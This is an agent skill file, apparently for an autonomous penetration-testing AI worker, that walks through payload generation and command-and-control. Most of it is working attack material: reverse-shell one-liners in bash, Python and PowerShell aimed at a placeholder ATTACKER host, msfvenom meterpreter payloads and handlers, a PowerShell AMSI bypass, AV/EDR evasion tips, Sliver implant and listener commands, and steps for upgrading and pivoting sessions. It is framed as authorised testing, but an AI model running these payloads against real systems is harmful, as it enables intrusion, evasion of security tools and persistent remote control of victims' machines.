---
name: payload-c2
description: "Invoke skill when the engagement authorizes payload generation and command-and-control: msfvenom and sliver implant generation, stager vs stageless choice, encoders and packing, AV/EDR evasion, listener setup, and session handling."
---

# Payloads and C2

Weaponization / Resource Development. Companion to `metasploit` and `edr-bypass-re`. Standing finding quality gates apply — a payload is proven when a session comes back, not when the file is generated.

## Boundaries

- Generate the smallest payload that answers the intent. A one-liner reverse shell beats a 90 MB implant when the target can reach you.
- Every listener needs a port the worker can actually receive on. Check egress before generating anything.
- Record the exact generation command and the file hash in the fact — a payload you cannot regenerate is not evidence.
- `HOME=/tmp` is mandatory for every msfconsole/msfvenom call (the worker rootfs is read-only).

## Phase 1: pick the transport

| Situation | Transport |
|---|---|
| Target can reach the worker directly | raw TCP reverse shell, `nc -e`, bash `/dev/tcp` |
| Only 80/443 egress | HTTPS beacon (sliver `https`), or msf `reverse_https` |
| Only DNS egress | DNS beacon (sliver `dns`) |
| No egress at all | bind shell, or a tunnel back through an existing pivot |
| Need a stable, featureful session | sliver implant (mTLS/WireGuard) |

## Phase 2: one-liners first

```bash
# bash
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
# python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
# powershell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```

Listener: `nc -lvnp 4444` (rlwrap is not in the image; no line editing, that is fine).

## Phase 3: msfvenom when a format is needed

```bash
export HOME=/tmp
# ELF, staged
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=ATTACKER LPORT=4444 -f elf -o /tmp/s.elf
# Windows exe, stageless
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=ATTACKER LPORT=443 -f exe -o /tmp/s.exe
# encoded (see phase 4)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -e x64/xor_dynamic -i 8 -f exe -o /tmp/s.exe
# script formats
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f python
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f powershell
```

Handler:

```bash
export HOME=/tmp
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST ATTACKER; set LPORT 4444; run -j"
sleep 5; msfconsole -q -x "sessions -l"
```

## Phase 4: evasion

- Encoders are weak against modern AV; use them for bad-character avoidance, not as the primary evasion
- Better: stageless + a custom template (`-x /path/legit.exe -k`), or a signed binary proxy
- Best for Windows: sliver's `--canary`/`-- evasion` flags, or a loader (donut, `sRDI` — neither is in the image, build the loader on a Windows host) around shellcode
- AMSI: `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)`
- PowerShell logging: `-nop -w hidden -enc <base64>` for the initial call only; long base64 is itself a signature
- Check the result against the target's EDR, not against VirusTotal alone

## Phase 5: sliver C2

```bash
# start the server once per task, in the background
sliver-server daemon >/tmp/sliver.log 2>&1 &
sleep 3
# generate an implant
sliver-client new-profile --name p1 --mtls ATTACKER:8888
sliver-client profiles generate --profile p1 --os linux --arch amd64 --save /tmp/impl
# listener
sliver-client mtls --lhost ATTACKER --lport 8888
# after execution
sliver-client sessions
sliver-client use <session-id>
```

Sliver beats msf when you need: multiple concurrent sessions, a real file transfer, port forwarding, or SOCKS into the target network. Use msf when the exploit module already exists.

## Phase 6: session handling

- Upgrade a dumb shell: `python3 -c 'import pty;pty.spawn("/bin/bash")'`, then `Ctrl-Z`, `stty raw -echo; fg`, `export TERM=xterm`
- Record the session ID and the host in a fact immediately
- `record_capability` with `held` the moment a session is stable — that is the foothold the planner needs
- Pivot from the session with chisel/ligolo rather than a second payload

## Completion self-check

- [ ] The transport was chosen from the egress reality, not by habit
- [ ] The generation command and file hash are recorded
- [ ] A session actually came back
- [ ] The session is recorded as a held capability
- [ ] The listener port is documented for the operator

## Worker checklist

- [ ] Egress checked before generating (can the target reach the worker?)
- [ ] `HOME=/tmp` exported for every msf call
- [ ] Listener started before the payload is delivered
- [ ] `run -j` + `sleep` + `sessions -l`, never a blocking `run`
- [ ] Payload hash and command in the fact evidence
- [ ] `report_finding` only after a session is established

## Penetration testing checklist

- [ ] Transport matched to the egress path
- [ ] One-liner attempted before a compiled payload
- [ ] Staged vs stageless chosen deliberately
- [ ] Encoder/template evasion applied where AV is present
- [ ] AMSI bypass applied on Windows PowerShell paths
- [ ] Listener confirmed reachable
- [ ] Session upgraded to a PTY
- [ ] Capability recorded and pivot path identified
